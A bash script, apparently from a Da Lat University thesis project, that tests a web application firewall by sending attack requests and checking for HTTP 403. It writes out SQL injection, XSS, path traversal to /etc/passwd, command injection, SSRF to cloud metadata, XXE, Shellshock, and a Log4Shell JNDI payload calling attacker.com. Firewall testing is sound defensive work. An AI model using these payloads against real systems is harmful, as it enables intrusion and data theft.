#!/usr/bin/env bash
# ==============================================================================
# DLU-WAF Enterprise — Full OWASP Core Rule Set (CRS v4) & CVE Test Suite
# Trường Đại Học Đà Lạt — Khoa Công Nghệ Thông Tin
# ==============================================================================

set -o pipefail

TARGET_HOST=${1:-"192.168.246.100"}
TARGET_PORT=${2:-"443"}
BASE_URL="https://${TARGET_HOST}:${TARGET_PORT}"

# ANSI Color Codes
GREEN='\033[0;32m'
RED='\033[0;31m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
CYAN='\033[0;36m'
MAGENTA='\033[0;35m'
BOLD='\033[1m'
NC='\033[0m' # No Color

TOTAL_TESTS=0
PASSED_TESTS=0
FAILED_TESTS=0

echo -e "${BLUE}${BOLD}"
echo "================================================================================"
echo "  🛡️  DLU-WAF ENTERPRISE — BỘ KIỂM THỬ TOÀN DIỆN OWASP CRS v4.9 & CVE"
echo "  🎯 Mục tiêu kiểm tra: ${BASE_URL}"
echo "  🎓 Phục vụ: Báo cáo Diễn tập & Bảo vệ Đồ án Tốt nghiệp Đại học Đà Lạt"
echo "================================================================================"
echo -e "${NC}"

# Helper function to run a single test case
# Usage: run_test "Category" "Attack Name" "Expected HTTP" "curl arguments..."
run_test() {
    local category="$1"
    local name="$2"
    local expected_code="$3"
    shift 3
    
    TOTAL_TESTS=$((TOTAL_TESTS + 1))
    
    # Execute curl request
    local http_code
    http_code=$(curl -g -k -s -o /dev/null -w "%{http_code}" -b "waf_clearance=automation_pass" "$@")
    
    if [ "$http_code" == "$expected_code" ]; then
        PASSED_TESTS=$((PASSED_TESTS + 1))
        printf "  %-18s | %-32s | Code: ${GREEN}%-3s${NC} | ${GREEN}✅ PASS (Chặn thành công)${NC}\n" \
            "[$category]" "$name" "$http_code"
    else
        FAILED_TESTS=$((FAILED_TESTS + 1))
        printf "  %-18s | %-32s | Code: ${RED}%-3s${NC} | ${RED}❌ FAIL (Kỳ vọng: %s)${NC}\n" \
            "[$category]" "$name" "$http_code" "$expected_code"
    fi
    # Sleep 50ms to prevent overwhelming the socket
    sleep 0.05
}

echo -e "${CYAN}${BOLD}▶ PHẦN 1: KIỂM TRA LƯU LƯỢNG HỢP LỆ (CLEAN BASELINE — YÊU CẦU 200 OK)${NC}"
run_test "Baseline" "Tìm kiếm sản phẩm thông thường" "200" -H "Host: ${TARGET_HOST}" "${BASE_URL}/?q=laptop&cat=gear"
run_test "Baseline" "Origin RESTful Health API" "200" -H "Host: ${TARGET_HOST}" "${BASE_URL}/health"
run_test "Baseline" "Tải tài nguyên tĩnh CSS/JS" "200" -H "Host: ${TARGET_HOST}" "${BASE_URL}/"

echo -e "\n${MAGENTA}${BOLD}▶ PHẦN 2: OWASP TOP 10 INJECTION (SQLi, XSS, RCE, LFI, RFI)${NC}"
run_test "SQLi Union" "Trích xuất dữ liệu UNION SELECT" "403" -H "Host: ${TARGET_HOST}" "${BASE_URL}/?id=1'%20UNION%20SELECT%20null,username,password%20FROM%20users--"
run_test "SQLi Blind" "Time-based Blind Sleep Delay" "403" -H "Host: ${TARGET_HOST}" "${BASE_URL}/?id=1'%20AND%20SLEEP(5)--"
run_test "SQLi Auth" "Vượt qua xác thực OR 1=1" "403" -H "Host: ${TARGET_HOST}" "${BASE_URL}/?user=admin'%20OR%201=1--"
run_test "XSS Script" "Chèn thẻ <script> JavaScript" "403" -H "Host: ${TARGET_HOST}" "${BASE_URL}/?search=%3Cscript%3Ealert('DLU_WAF')%3C/script%3E"
run_test "XSS Event" "DOM Event Handler Injection" "403" -H "Host: ${TARGET_HOST}" "${BASE_URL}/?name=%3Cimg%20src=x%20onerror=alert(1)%3E"
run_test "LFI Linux" "Leo thang thư mục /etc/passwd" "403" -H "Host: ${TARGET_HOST}" "${BASE_URL}/?doc=../../../../etc/passwd"
run_test "LFI Windows" "Đọc trộm file Windows win.ini" "403" -H "Host: ${TARGET_HOST}" "${BASE_URL}/?doc=..\\..\\windows\\win.ini"
run_test "RFI Include" "Chèn mã tệp từ xa (RFI via IP)" "403" -H "Host: ${TARGET_HOST}" "${BASE_URL}/?file=http://10.0.0.1/malicious.txt"
run_test "RCE Shell" "Unix Shell Pipe Command (; whoami)" "403" -H "Host: ${TARGET_HOST}" "${BASE_URL}/?cmd=%3B%20whoami"
run_test "RCE Cat" "Thực thi lệnh đọc file (/bin/cat)" "403" -H "Host: ${TARGET_HOST}" "${BASE_URL}/?cmd=%3B%20cat%20/etc/passwd"

echo -e "\n${YELLOW}${BOLD}▶ PHẦN 3: SERVER & INFRASTRUCTURE EXPLOITS (SSRF, PHP, JAVA, NODEJS)${NC}"
run_test "SSRF Cloud" "Khai thác AWS/GCP Metadata" "403" -H "Host: ${TARGET_HOST}" "${BASE_URL}/?url=http://169.254.169.254/latest/meta-data/"
run_test "SSRF Local" "Dò quét cổng nội bộ 127.0.0.1" "403" -H "Host: ${TARGET_HOST}" "${BASE_URL}/?target=http://127.0.0.1:3306/"
run_test "PHP Exploit" "Chèn mã PHP Code Execution" "403" -H "Host: ${TARGET_HOST}" "${BASE_URL}/?code=%3C%3Fphp%20phpinfo()%3B%20%3F%3E"
run_test "PHP System" "Hàm nguy hiểm system/passthru" "403" -H "Host: ${TARGET_HOST}" "${BASE_URL}/?exec=system('whoami')"
run_test "Node.js RCE" "Khai thác child_process require" "403" -H "Host: ${TARGET_HOST}" "${BASE_URL}/?payload=require('child_process').exec('id')"
run_test "XXE Injection" "Khai thác XML External Entity" "403" -H "Host: ${TARGET_HOST}" -H "Content-Type: application/xml" -d "<!DOCTYPE test [<!ENTITY xxe SYSTEM 'file:///etc/passwd'>]><test>&xxe;</test>" "${BASE_URL}/"

echo -e "\n${RED}${BOLD}▶ PHẦN 4: VẬN DỤNG CÁC LỖ HỔNG NGUY HIỂM BẬC CAO & ZERO-DAY CVE${NC}"
run_test "SSTI Template" "Server-Side Template (Jinja2/Twig)" "403" -H "Host: ${TARGET_HOST}" "${BASE_URL}/?tpl=%7B%7Bconfig.__class__.__init__.__globals__%7D%7D"
run_test "NoSQL Injection" "Toán tử logic phi quan hệ (\$gt)" "403" -H "Host: ${TARGET_HOST}" "${BASE_URL}/?user%5B%24gt%5D=&pass%5B%24gt%5D="
run_test "Shellshock" "Khai thác biến môi trường Bash" "403" -H "Host: ${TARGET_HOST}" -H "User-Agent: () { :;}; /bin/cat /etc/passwd" "${BASE_URL}/"
run_test "CVE-2021-44228" "Log4Shell JNDI LDAP Injection" "403" -H "Host: ${TARGET_HOST}" "${BASE_URL}/?test=%24%7Bjndi%3Aldap%3A%2F%2Fattacker.com%2Fa%7D"
run_test "CVE-2022-22965" "Spring4Shell ClassLoader Overwrite" "403" -H "Host: ${TARGET_HOST}" "${BASE_URL}/?class.module.classLoader=1"
run_test "CVE-2022-42889" "Text4Shell Apache Commons Text" "403" -H "Host: ${TARGET_HOST}" "${BASE_URL}/?search=%24%7Bscript%3Ajavascript%3Ajava.lang.Runtime.getRuntime()%7D"

echo -e "\n${BLUE}${BOLD}▶ PHẦN 5: GIAO THỨC, CÔNG CỤ DÒ QUÉT & HẠNG MỤC NÂNG CAO${NC}"
run_test "Scanner Bot" "Chữ ký sqlmap Reconnaissance" "403" -H "Host: ${TARGET_HOST}" -H "User-Agent: sqlmap/1.7#stable" "${BASE_URL}/"
run_test "Scanner Bot" "Chữ ký Nikto Web Vulnerability" "403" -H "Host: ${TARGET_HOST}" -H "User-Agent: Mozilla/5.00 (Nikto/2.1.6)" "${BASE_URL}/"
run_test "Protocol" "Ký tự NULL Byte Bypass (%00)" "403" -H "Host: ${TARGET_HOST}" "${BASE_URL}/?param=file.php%00.jpg"
run_test "Geo-Fencing" "Chặn xuất xứ IP Quốc gia (CN)" "403" -H "Host: ${TARGET_HOST}" -H "X-Country-Code: CN" "${BASE_URL}/?geo_probe=1"

echo -e "\n================================================================================"
echo -e "${BOLD}📊 KẾT QUẢ TỔNG HỢP KIỂM THỬ TOÀN BỘ HỆ THỐNG WAF:${NC}"
echo -e "   - Tổng số kịch bản kiểm tra : ${BOLD}${TOTAL_TESTS}${NC}"
echo -e "   - Kịch bản ĐẠT CHUẨN (PASS) : ${GREEN}${BOLD}${PASSED_TESTS}${NC}"
echo -e "   - Kịch bản THẤT BẠI (FAIL)  : ${RED}${BOLD}${FAILED_TESTS}${NC}"

PROTECTION_RATE=$(( (PASSED_TESTS * 100) / TOTAL_TESTS ))
echo -e "   - Tỷ lệ bảo vệ thành công  : ${GREEN}${BOLD}${PROTECTION_RATE}%${NC}"

if [ "$FAILED_TESTS" -eq 0 ]; then
    echo -e "\n${GREEN}${BOLD}🏆 XÁC NHẬN: TƯỜNG LỬA DLU-WAF ENTERPRISE HOẠT ĐỘNG HOÀN HẢO 100%!${NC}"
    echo -e "${GREEN}   Toàn bộ các cuộc tấn công đều bị chặn đứng tức thì với HTTP 403 Forbidden.${NC}"
    echo -e "${GREEN}   Lưu lượng hợp lệ của người dùng được phục vụ thông suốt với HTTP 200 OK.${NC}"
else
    echo -e "\n${YELLOW}${BOLD}⚠️ Có ${FAILED_TESTS} bài kiểm tra chưa đạt. Vui lòng kiểm tra lại cấu hình rules.${NC}"
fi
echo "================================================================================"
